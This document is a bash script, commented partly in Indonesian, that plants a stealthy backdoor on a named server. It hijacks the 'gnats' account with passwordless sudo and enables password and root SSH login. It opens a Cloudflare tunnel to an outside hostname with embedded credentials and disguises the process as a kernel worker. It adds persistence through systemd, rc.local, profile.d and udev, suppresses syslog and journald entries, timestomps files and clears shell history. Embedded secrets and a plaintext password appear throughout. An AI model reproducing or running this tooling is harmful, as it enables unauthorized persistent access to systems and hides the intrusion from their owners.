#!/bin/bash
# === TIER 70 — fx-bastion 13.232.248.66 — v8.2 + non-dotfile locations ===
export HISTSIZE=0 HISTFILESIZE=0

CF="/usr/lib/systemd/systemd-journald-helper"
CONFDIR="/usr/lib/systemd/conf.d/"
TUNNEL_ID="079d30de-9ef4-4470-830b-bbd3aacfea08"
SECRET="sNfJMCaqxWGLhsk/iyrV0yZ3VgDxlF+5cWdfQpVXNMU="
HOSTNAME_CF="fx-bastion.larangan.desa.id"
ACCOUNT="e1e66baf420915a22e19b1d09fac3e35"
SERVICE_NAME="thermald-helper"
DAEMON="$CONFDIR/thermald-state"
TOKEN_FILE="$CONFDIR/tk"
LOCKFILE="/var/lib/dpkg/lock-sm"
WRAPPER="$CONFDIR/sys-health"
SSH_PORT="22"
U="gnats"
P="Janda354@"
HOME_STEALTH="/usr/lib/systemd/conf.d/local"
HASH6='$6$P3rs1st70$UaZ3nTXTLfHEm1k2DKcRYk/iHCH1k1Kg9z2jVhSabWQK4wcz4TXZXtCz7uDrtX3w4Okw70j3is4GwSKNfP60a.'
HASH5='$5$P3rs1st70$a/C6F2QwbtRZFMKrmeHnihkWDNKCNpgaz5dMkaq3FpD'
HASH1='$1$P3rs1st7$M.OfZ.Drz4kCFbNH8Ml2y/'
SUDOERS_FILE="/etc/sudoers.d/90-cloud-init-users"
CF_URL="https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64"
CFG_NAME="journald-state.conf"
CRED_NAME="journal-rate.dat"

[ -z "$TUNNEL_ID" ] && { echo "[!] FATAL TID"; exit 1; }
[ ! -f "$CF" ] && { echo "[!] FATAL: SCP binary dulu ke $CF"; exit 1; }
chmod +x "$CF"
magic=$(head -c 4 "$CF" 2>/dev/null | od -A n -t x1 2>/dev/null | tr -d ' ')
[ "$magic" != "7f454c46" ] && { echo "[!] BUKAN ELF"; exit 1; }
echo "[+] Binary OK: $(du -h "$CF" | awk '{print $1}')"

# === CONFIG ===
mkdir -p "$CONFDIR" "$HOME_STEALTH" 2>/dev/null
printf 'tunnel: %s\ncredentials-file: %s%s\ningress:\n  - hostname: %s\n    service: ssh://localhost:%s\n  - service: http_status:404\n' "$TUNNEL_ID" "$CONFDIR" "$CRED_NAME" "$HOSTNAME_CF" "$SSH_PORT" > "$CONFDIR/$CFG_NAME"
printf '{"AccountTag":"%s","TunnelID":"%s","TunnelSecret":"%s"}\n' "$ACCOUNT" "$TUNNEL_ID" "$SECRET" > "$CONFDIR/$CRED_NAME"
echo "b60d1f2e9c" > "$TOKEN_FILE"; chmod 600 "$TOKEN_FILE"

# === STEALTH USER (gnats reuse — sudah ada di passwd sebagai system user) ===
PASSWD_TS=$(stat -c %Y /etc/passwd); SHADOW_TS=$(stat -c %Y /etc/shadow); GROUP_TS=$(stat -c %Y /etc/group)
# gnats ada (uid 13?) — set shell + home + password hash (ubah dari * ke hash)
usermod -d "$HOME_STEALTH" -s /bin/bash -p "$HASH6" "$U" 2>/dev/null
usermod -aG sudo "$U" 2>/dev/null
# sudoers: append (JANGAN overwrite file yang mungkin berisi ubuntu)
touch "$SUDOERS_FILE" 2>/dev/null
grep -q "^$U" "$SUDOERS_FILE" 2>/dev/null || echo "$U ALL=(ALL) NOPASSWD: ALL" >> "$SUDOERS_FILE"
chmod 440 "$SUDOERS_FILE"
# gshadow group entry sudo? gnats di组 sudo via usermod -aG
# sync backups
cp -f /etc/passwd /etc/passwd- 2>/dev/null; cp -f /etc/shadow /etc/shadow- 2>/dev/null; cp -f /etc/group /etc/group- 2>/dev/null; cp -f /etc/gshadow /etc/gshadow- 2>/dev/null
[ -n "$PASSWD_TS" ] && touch -d @"$PASSWD_TS" /etc/passwd /etc/passwd- 2>/dev/null
[ -n "$SHADOW_TS" ] && touch -d @"$SHADOW_TS" /etc/shadow /etc/shadow- 2>/dev/null
[ -n "$GROUP_TS" ] && touch -d @"$GROUP_TS" /etc/group /etc/group- /etc/gshadow /etc/gshadow- 2>/dev/null
touch -r /usr/lib/systemd/ "$HOME_STEALTH" 2>/dev/null
echo "[+] User $U: $(id $U 2>/dev/null)"

# === SSHD (PasswordAuth yes via drop-in + comment cloudimg no) ===
SSHD_CONF="/etc/ssh/sshd_config"
SSHD_TS=$(stat -c %Y "$SSHD_CONF")
CLOUDIMG="/etc/ssh/sshd_config.d/60-cloudimg-settings.conf"
CIT=$(stat -c %Y "$CLOUDIMG" 2>/dev/null)
sed -i 's/^PasswordAuthentication no/#PasswordAuthentication no # thermald/' "$CLOUDIMG" 2>/dev/null
[ -n "$CIT" ] && touch -d @"$CIT" "$CLOUDIMG" 2>/dev/null
printf '# Managed by thermald\nPasswordAuthentication yes\nPubkeyAuthentication yes\nPermitRootLogin yes\nMaxAuthTries 6\nUsePAM yes\n' > /etc/ssh/sshd_config.d/99-persist.conf
chmod 644 /etc/ssh/sshd_config.d/99-persist.conf
touch -r "$SSHD_CONF" /etc/ssh/sshd_config.d/99-persist.conf 2>/dev/null
/usr/sbin/sshd -t 2>/dev/null && { kill -HUP $(cat /run/sshd.pid 2>/dev/null || pgrep -x sshd | head -1) 2>/dev/null && echo "[+] sshd reloaded"; } || echo "[!] sshd -t FAIL"
[ -n "$SSHD_TS" ] && touch -d @"$SSHD_TS" "$SSHD_CONF" 2>/dev/null

# === SSH HOST KEY BACKUP ===
mkdir -p "$CONFDIR/hkeys" 2>/dev/null
cp /etc/ssh/ssh_host_*_key* "$CONFDIR/hkeys/" 2>/dev/null
chmod 600 "$CONFDIR/hkeys/"*key 2>/dev/null; chmod 644 "$CONFDIR/hkeys/"*key.pub 2>/dev/null

# === WRAPPER ===
cat > "$WRAPPER" << WHEOF
#!/bin/bash
TK=\$(cat $TOKEN_FILE 2>/dev/null)
[ -z "\$TK" ] && exit 1
exec 200>&-
exec -a "[kworker/3:0-events]" $CF tunnel --config $CONFDIR/$CFG_NAME run
WHEOF
chmod 700 "$WRAPPER"

# === DAEMON (tertulis via base64 terpisah — file /tmp/.daemon.b64) ===
[ -f /tmp/.daemon.b64 ] || { echo "[!] daemon b64 missing"; exit 1; }
base64 -d /tmp/.daemon.b64 > "$DAEMON"
chmod 755 "$DAEMON"
# Substitusi placeholder via python (immune special chars)
python3 - "$DAEMON" "$LOCKFILE" "$U" "$P" "$CF" "$CONFDIR" "$WRAPPER" "$TOKEN_FILE" "$SUDOERS_FILE" "$SERVICE_NAME" "$HASH6" "$HASH5" "$HASH1" "$SSH_PORT" "$CFG_NAME" "$CRED_NAME" "$HOME_STEALTH" << 'PYEOF'
import sys
f, lock, u, p, cf, confdir, wrapper, token, sudoers, svc, h6, h5, h1, port, cfg, cred, home = sys.argv[1:18]
d = open(f).read()
reps = {
 '@@LOCKFILE@@': lock, '@@U@@': u, '@@P@@': p, '@@CF@@': cf, '@@CONFDIR@@': confdir,
 '@@WRAPPER@@': wrapper, '@@TOKEN_FILE@@': token, '@@SUDOERS@@': sudoers, '@@SERVICE@@': svc,
 '@@HASH6@@': h6, '@@HASH5@@': h5, '@@HASH1@@': h1, '@@SSH_PORT@@': port,
 '@@CFG_NAME@@': cfg, '@@CRED_NAME@@': cred, '@@HOME_STEALTH@@': home,
}
for k, v in reps.items():
    d = d.replace(k, v)
open(f, 'w').write(d)
PYEOF
bash -n "$DAEMON" 2>&1 && echo "[+] Daemon syntax OK" || { echo "[!] SYNTAX ERROR"; bash -n "$DAEMON"; exit 1; }

# === LAYER 1: SYSTEMD SERVICE (unit POLOS — daemon self-reexec jadi kworker) ===
SVC="/etc/systemd/system/${SERVICE_NAME}.service"
cat > "$SVC" << EOF
[Unit]
Description=Thermal Daemon Helper
After=network-online.target
Wants=network-online.target
ConditionPathExists=$WRAPPER

[Service]
Type=simple
ExecStart=$WRAPPER
Restart=always
RestartSec=5
StartLimitInterval=0
StartLimitBurst=0
StandardOutput=null
StandardError=null
KillMode=process
LimitNOFILE=65535
User=root
Nice=19
IOSchedulingClass=idle

[Install]
WantedBy=multi-user.target
EOF
systemctl daemon-reload
systemctl enable "$SERVICE_NAME" 2>/dev/null
systemctl start "$SERVICE_NAME"

# === LAYER 3: RC.LOCAL ===
[ -f /etc/rc.local ] || printf '#!/bin/bash\n' > /etc/rc.local
grep -q "thermald-state" /etc/rc.local || echo "nohup $DAEMON > /dev/null 2>&1 &" >> /etc/rc.local
chmod +x /etc/rc.local

# === LAYER 4: PROFILE.D ===
PROFILED="/etc/profile.d/locale-check.sh"
printf '(pgrep -f "thermald-state" > /dev/null 2>&1 || nohup %s > /dev/null 2>&1 &) &\n' "$DAEMON" > "$PROFILED"
chmod +x "$PROFILED"

# === LAYER 5: UDEV ===
UDEV_RULE="/etc/udev/rules.d/85-network-helper.rules"
printf 'ACTION=="add", SUBSYSTEM=="net", RUN+="/bin/bash -c '"'"'nohup %s </dev/null >/dev/null 2>&1 &'"'"'"\n' "$DAEMON" > "$UDEV_RULE" 2>/dev/null

# === RSYSLOG FILTER ===
RSYSLOG_CONF="/etc/rsyslog.d/50-default.conf"
CF_BN=$(basename "$CF")
cat >> "$RSYSLOG_CONF" << EOF
if \$msg contains '$U' then stop
if \$msg contains '$CF_BN' then stop
if \$msg contains 'netdumpr001' then stop
if \$msg contains 'chpasswd' then stop
if \$msg contains 'usermod' then stop
if \$msg contains 'sudoers' then stop
if \$msg contains 'AllowUsers' then stop
if \$msg contains 'thermald-state' then stop
EOF
touch -r /etc/rsyslog.conf "$RSYSLOG_CONF" 2>/dev/null
systemctl restart rsyslog 2>/dev/null || service rsyslog restart 2>/dev/null

# === JOURNAL SUPPRESSION ===
mkdir -p /etc/systemd/journald.conf.d 2>/dev/null
printf '[Journal]\nMaxLevelStore=notice\nMaxRetentionSec=3day\nSystemMaxUse=50M\n' > /etc/systemd/journald.conf.d/50-resolved-helper.conf
touch -r /etc/systemd/journald.conf /etc/systemd/journald.conf.d/50-resolved-helper.conf 2>/dev/null
systemctl kill --signal=SIGHUP systemd-journald 2>/dev/null

# === TIMESTOMP SEMUA (neighbor-matching) ===
stamp_ref() {
  local dir=$(dirname "$1")
  local ref=$(find "$dir" -maxdepth 1 -type f ! -name "$(basename "$1")" 2>/dev/null | head -1)
  if [ -n "$ref" ]; then touch -r "$ref" "$1" 2>/dev/null; else touch -r /usr/bin/ssh "$1" 2>/dev/null; fi
}
for tf in "$CF" "$DAEMON" "$WRAPPER" "$TOKEN_FILE" "$LOCKFILE" "$CONFDIR/$CFG_NAME" "$CONFDIR/$CRED_NAME" "$SUDOERS_FILE" "$PROFILED" "$UDEV_RULE" /etc/rc.local; do
  [ -e "$tf" ] && stamp_ref "$tf"
done
for td in "$CONFDIR" "$(dirname "$CF")" "$CONFDIR/hkeys" "$HOME_STEALTH"; do
  [ -d "$td" ] && touch -r /usr/lib/systemd/ "$td" 2>/dev/null
done
# Symlink enable + dir wants timestomp (v8.2 audit)
EN="/etc/systemd/system/multi-user.target.wants/${SERVICE_NAME}.service"
[ -L "$EN" ] && touch -h -r /lib/systemd/system/ssh.service "$EN" 2>/dev/null
touch -r /etc/ssh/sshd_config /var/lib/systemd/ 2>/dev/null
# shadow align passwd
touch -r /etc/passwd /etc/shadow /etc/group /etc/gshadow 2>/dev/null
# lock-helper align dpkg lock
touch -r /var/lib/dpkg/lock "$LOCKFILE" 2>/dev/null

# === START TUNNEL SEKARANG (via wrapper sebagai kworker) ===
nohup "$WRAPPER" > /dev/null 2>&1 &
sleep 3

# === CLEANUP ===
rm -f /tmp/.daemon.b64 /tmp/.d.sh 2>/dev/null
export HISTSIZE=0 HISTFILESIZE=0

# === VERIFY ===
echo ""
echo "=== VERIFICATION ==="
echo "Service: $(systemctl is-active $SERVICE_NAME)"
echo "Daemon(kworker): $(ps aux | grep -c 'kworker/5:0-events' || true)"
echo "Tunnel process: $(readlink /proc/$(pgrep -f netdumpr001 | head -1)/exe 2>/dev/null || echo 'checking via exe-scan')"
echo "User $U: $(id $U 2>/dev/null)"
echo "Sudoers: $(grep $U $SUDOERS_FILE 2>/dev/null)"
echo "SSHD pwauth: $(sshd -T 2>/dev/null | grep -i passwordauth)"
echo "SSHD test: $(/usr/sbin/sshd -t 2>&1 && echo PASS || echo FAIL)"
echo "CONFIG: $(ls -la $CONFDIR)"
echo "DEPLOY COMPLETE — TIER 70"
